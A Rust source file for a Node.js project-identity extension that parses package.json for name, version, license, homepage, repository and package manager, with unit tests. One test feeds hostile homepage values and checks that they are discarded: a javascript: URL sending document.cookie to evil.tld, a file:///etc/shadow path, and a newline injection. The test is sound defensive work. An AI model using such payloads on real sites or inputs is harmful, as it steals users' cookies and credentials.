//! Node.js stack `project_identity` + `project_units` providers.
//!
//! Parse and read failures fall back to defaults but are logged, so a
//! malformed manifest does not look like a missing one.

// `allow`, not `expect`: the suppression is cfg-scoped to `test`, so an
// `#[expect]` would fire `unfulfilled_lint_expectations` in non-test builds.
#![cfg_attr(
    test,
    allow(
        clippy::unwrap_used,
        reason = "fixture setup and assertions in this crate's tests unwrap freely; a failed unwrap is a failed test"
    )
)]

mod package_json;
mod package_manager;
mod repo_url;
mod units;

use ops_about::identity::{ParsedManifest, provide_identity_from_manifest};
use ops_core::project_identity::{AboutFieldDef, base_about_fields, insert_homepage_field};
use ops_extension::{Context, DataProvider, DataProviderError, ExtensionType};

use package_json::{PackageJson, parse_package_json};
use package_manager::detect_package_manager;

const NAME: &str = "about-node";
const DESCRIPTION: &str = "Node project identity";
const SHORTNAME: &str = "about-node";
const DATA_PROVIDER_NAME: &str = "project_identity";

/// Datasource extension supplying the Node stack's about providers.
#[non_exhaustive]
pub struct AboutNodeExtension;

ops_extension::impl_extension! {
    AboutNodeExtension,
    name: NAME,
    description: DESCRIPTION,
    shortname: SHORTNAME,
    types: ExtensionType::DATASOURCE,
    stack: Some(ops_core::stack::Stack::Node),
    data_provider_name: Some(DATA_PROVIDER_NAME),
    register_data_providers: |_self, registry| {
        let _ = registry.register(DATA_PROVIDER_NAME, Box::new(NodeIdentityProvider));
        let _ = registry.register(units::PROVIDER_NAME, Box::new(units::NodeUnitsProvider));
    },
    factory: NODE_ABOUT_FACTORY = |_, _| {
        Some((NAME, Box::new(AboutNodeExtension)))
    },
}

struct NodeIdentityProvider;

impl DataProvider for NodeIdentityProvider {
    fn name(&self) -> &'static str {
        DATA_PROVIDER_NAME
    }

    fn about_fields(&self) -> Vec<AboutFieldDef> {
        let mut fields = base_about_fields();
        insert_homepage_field(&mut fields);
        fields
    }

    fn provide(&self, ctx: &mut Context) -> Result<serde_json::Value, DataProviderError> {
        provide_identity_from_manifest(ctx.working_directory(), |root| {
            let PackageJson {
                name,
                version,
                description,
                license,
                homepage,
                repository,
                authors,
                engines_node,
                has_packagemanager,
            } = parse_package_json(root).unwrap_or_default();

            let pkg_manager = detect_package_manager(root, has_packagemanager.as_deref());
            let stack_detail = build_stack_detail(engines_node.as_deref(), pkg_manager);

            // A single-package project (no workspaces declaration) keeps `None`,
            // so the row stays hidden.
            let members = units::resolved_members(root);
            let module_count = (!members.is_empty()).then_some(members.len());

            ParsedManifest::build(|m| {
                m.name = name;
                m.version = version;
                m.description = description;
                m.license = license;
                m.authors = authors;
                m.homepage = homepage;
                m.repository = repository;
                m.stack_label = "Node";
                m.stack_detail = stack_detail;
                m.module_label = "packages";
                m.module_count = module_count;
            })
        })
    }
}

fn build_stack_detail(engine_node: Option<&str>, pkg_manager: Option<&str>) -> Option<String> {
    match (engine_node, pkg_manager) {
        (Some(v), Some(pm)) => Some(format!("Node {v} · {pm}")),
        (Some(v), None) => Some(format!("Node {v}")),
        (None, Some(pm)) => Some(pm.to_string()),
        (None, None) => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use ops_core::project_identity::ProjectIdentity;

    use ops_about::test_support::write_file as write;

    fn identity_for(dir: &std::path::Path) -> ProjectIdentity {
        let mut ctx = ops_extension::Context::test_context(dir.to_path_buf());
        serde_json::from_value(NodeIdentityProvider.provide(&mut ctx).unwrap()).unwrap()
    }

    #[test]
    fn build_stack_detail_both_set() {
        assert_eq!(
            build_stack_detail(Some(">=18"), Some("pnpm")),
            Some("Node >=18 · pnpm".to_string())
        );
    }

    #[test]
    fn build_stack_detail_engine_only() {
        assert_eq!(build_stack_detail(Some(">=18"), None), Some("Node >=18".to_string()));
    }

    #[test]
    fn build_stack_detail_pm_only() {
        assert_eq!(build_stack_detail(None, Some("pnpm")), Some("pnpm".to_string()));
    }

    #[test]
    fn build_stack_detail_neither() {
        assert_eq!(build_stack_detail(None, None), None);
    }

    #[test]
    fn provider_name() {
        assert_eq!(NodeIdentityProvider.name(), "project_identity");
    }

    #[test]
    fn about_fields_include_homepage() {
        let fields = NodeIdentityProvider.about_fields();
        assert!(fields.iter().any(|f| f.id == "homepage"));
    }

    #[test]
    fn provider_drops_hostile_homepage_from_identity() {
        for homepage in [
            "javascript:fetch('https://evil.tld/?c='+document.cookie)",
            "file:///etc/shadow",
            // JSON `\n` escape, so the deserialised value carries a real LF.
            "https://demo.dev\\nINJECT",
        ] {
            let dir = tempfile::tempdir().unwrap();
            write(
                &dir.path().join("package.json"),
                &format!("{{\"name\":\"x\",\"homepage\":\"{homepage}\"}}"),
            );
            let id = identity_for(dir.path());
            assert!(
                id.homepage.is_none(),
                "hostile homepage {homepage:?} must reach identity as None"
            );
            assert_eq!(id.name, "x");
        }
    }

    #[test]
    fn malformed_package_json_warns_once_across_both_providers() {
        let dir = tempfile::tempdir().unwrap();
        write(&dir.path().join("package.json"), "{ \"name\": ");

        let (logs, ()) = ops_core::test_utils::capture_tracing(tracing::Level::WARN, || {
            let mut ctx = ops_extension::Context::test_context(dir.path().to_path_buf());
            let _ = NodeIdentityProvider.provide(&mut ctx).unwrap();
            let _ = units::NodeUnitsProvider.provide(&mut ctx).unwrap();
        });

        assert_eq!(
            logs.matches("failed to parse package.json").count(),
            1,
            "expected exactly one parse-failure warn: {logs}"
        );
        assert!(
            logs.contains("recovery=\"defaults\""),
            "the warn must carry the recovery field: {logs}"
        );
    }

    #[test]
    fn parse_minimal_package_json() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{
  "name": "my-pkg",
  "version": "1.2.3",
  "description": "Demo package",
  "license": "MIT",
  "author": "Alice <a@example.com>",
  "homepage": "https://demo.dev",
  "repository": "github:user/repo"
}"#,
        );
        let id = identity_for(dir.path());
        assert_eq!(id.name, "my-pkg");
        assert_eq!(id.version.as_deref(), Some("1.2.3"));
        assert_eq!(id.description.as_deref(), Some("Demo package"));
        assert_eq!(id.license.as_deref(), Some("MIT"));
        assert_eq!(id.stack_label, "Node");
        assert_eq!(id.module_label, "packages");
        assert_eq!(id.module_count, None);
        assert_eq!(id.homepage.as_deref(), Some("https://demo.dev"));
        assert_eq!(id.repository.as_deref(), Some("https://github.com/user/repo"));
        assert_eq!(id.authors, vec!["Alice <a@example.com>"]);
    }

    #[test]
    fn workspace_module_count_equals_the_units_provider_length() {
        for (label, root_pkg, pnpm_yaml) in [
            ("npm workspaces", r#"{ "name": "root", "workspaces": ["packages/*"] }"#, None),
            ("pnpm-workspace.yaml", r#"{ "name": "root" }"#, Some("packages:\n  - 'packages/*'\n")),
        ] {
            let dir = tempfile::tempdir().unwrap();
            write(&dir.path().join("package.json"), root_pkg);
            if let Some(yaml) = pnpm_yaml {
                write(&dir.path().join("pnpm-workspace.yaml"), yaml);
            }
            write(
                &dir.path().join("packages/alpha/package.json"),
                r#"{ "name": "alpha", "version": "1.0.0" }"#,
            );
            write(
                &dir.path().join("packages/beta/package.json"),
                r#"{ "name": "beta", "version": "2.0.0" }"#,
            );
            // A directory under the glob without a package.json must not be counted.
            std::fs::create_dir_all(dir.path().join("packages/not-a-pkg")).unwrap();

            let mut ctx = ops_extension::Context::test_context(dir.path().to_path_buf());
            let identity: ProjectIdentity =
                serde_json::from_value(NodeIdentityProvider.provide(&mut ctx).unwrap()).unwrap();
            let units: Vec<ops_core::project_identity::ProjectUnit> =
                serde_json::from_value(units::NodeUnitsProvider.provide(&mut ctx).unwrap())
                    .unwrap();

            assert_eq!(units.len(), 2, "{label}: two members resolve, one does not");
            assert_eq!(
                identity.module_count,
                Some(units.len()),
                "{label}: the packages row must equal the units list length"
            );
        }
    }

    #[test]
    fn parse_author_object_and_contributors() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{
  "name": "x",
  "author": { "name": "Alice", "email": "a@example.com" },
  "contributors": [
    "Bob <b@example.com>",
    { "name": "Carol" }
  ]
}"#,
        );
        let id = identity_for(dir.path());
        assert_eq!(id.authors, vec!["Alice <a@example.com>", "Bob <b@example.com>", "Carol"]);
    }

    #[test]
    fn parse_repository_object_with_git_plus_url() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{
  "name": "x",
  "repository": { "type": "git", "url": "git+https://github.com/o/r.git" }
}"#,
        );
        let id = identity_for(dir.path());
        assert_eq!(id.repository.as_deref(), Some("https://github.com/o/r"));
    }

    #[test]
    fn detects_pnpm_via_workspace_file() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{ "name": "x", "engines": { "node": ">=18" } }"#,
        );
        write(&dir.path().join("pnpm-workspace.yaml"), "packages:\n  - 'packages/*'\n");
        let id = identity_for(dir.path());
        assert_eq!(id.stack_detail.as_deref(), Some("Node >=18 · pnpm"));
    }

    #[test]
    fn detects_yarn_via_lockfile() {
        let dir = tempfile::tempdir().unwrap();
        write(&dir.path().join("package.json"), r#"{ "name": "x" }"#);
        write(&dir.path().join("yarn.lock"), "# yarn\n");
        let id = identity_for(dir.path());
        assert_eq!(id.stack_detail.as_deref(), Some("yarn"));
    }

    #[test]
    fn package_manager_field_takes_precedence() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{ "name": "x", "packageManager": "pnpm@9.0.0" }"#,
        );
        write(&dir.path().join("yarn.lock"), "");
        let id = identity_for(dir.path());
        assert_eq!(id.stack_detail.as_deref(), Some("pnpm"));
    }

    #[test]
    fn fallback_to_dir_name_when_no_package_json() {
        let dir = tempfile::tempdir().unwrap();
        let id = identity_for(dir.path());
        assert_eq!(id.stack_label, "Node");
        assert!(id.version.is_none());
    }

    #[test]
    fn git_remote_fallback_when_no_repository_field() {
        let dir = tempfile::tempdir().unwrap();
        write(&dir.path().join("package.json"), r#"{ "name": "x" }"#);
        let git_dir = dir.path().join(".git");
        std::fs::create_dir(&git_dir).unwrap();
        std::fs::write(
            git_dir.join("config"),
            "[remote \"origin\"]\n\turl = https://github.com/o/r.git\n",
        )
        .unwrap();
        let id = identity_for(dir.path());
        assert_eq!(id.repository.as_deref(), Some("https://github.com/o/r"));
    }

    #[test]
    fn license_object_form() {
        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{ "name": "x", "license": { "type": "Apache-2.0" } }"#,
        );
        let id = identity_for(dir.path());
        assert_eq!(id.license.as_deref(), Some("Apache-2.0"));
    }

    #[test]
    fn extension_registers_both_providers_and_each_answers() {
        use ops_extension::{DataRegistry, Extension};

        let mut registry = DataRegistry::new();
        AboutNodeExtension.register_data_providers(&mut registry);
        assert_eq!(
            registry.provider_names(),
            vec!["project_identity", "project_units"],
            "both providers must land under distinct keys — a key collision \
             inside the closure would reject one with no failure anywhere"
        );

        let dir = tempfile::tempdir().unwrap();
        write(
            &dir.path().join("package.json"),
            r#"{ "name": "root", "workspaces": ["packages/*"] }"#,
        );
        write(
            &dir.path().join("packages/alpha/package.json"),
            r#"{ "name": "alpha", "version": "1.0.0" }"#,
        );
        let mut ctx = ops_extension::Context::test_context(dir.path().to_path_buf());

        let identity =
            registry.provide("project_identity", &mut ctx).expect("identity provider must answer");
        assert_eq!(identity["stack_label"], serde_json::json!("Node"));

        let units =
            registry.provide("project_units", &mut ctx).expect("units provider must answer");
        assert_eq!(
            units.as_array().and_then(|a| a.first()).and_then(|u| u.get("name")),
            Some(&serde_json::json!("alpha")),
            "units payload must list the workspace member: {units}"
        );
    }

    #[test]
    fn factory_yields_the_node_about_extension_with_declared_metadata() {
        use ops_extension::Extension;

        let cfg = ops_core::config::Config::empty();
        let (name, ext) = (super::NODE_ABOUT_FACTORY)(&cfg, std::path::Path::new("."))
            .expect("factory must yield the extension");
        assert_eq!(name, NAME);
        assert_eq!(Extension::name(ext.as_ref()), "about-node");
        assert_eq!(ext.shortname(), SHORTNAME);
        assert_eq!(ext.stack(), Some(ops_core::stack::Stack::Node));
        assert!(ext.types().is_datasource());
        assert_eq!(ext.data_provider_name(), Some(DATA_PROVIDER_NAME));
    }
}
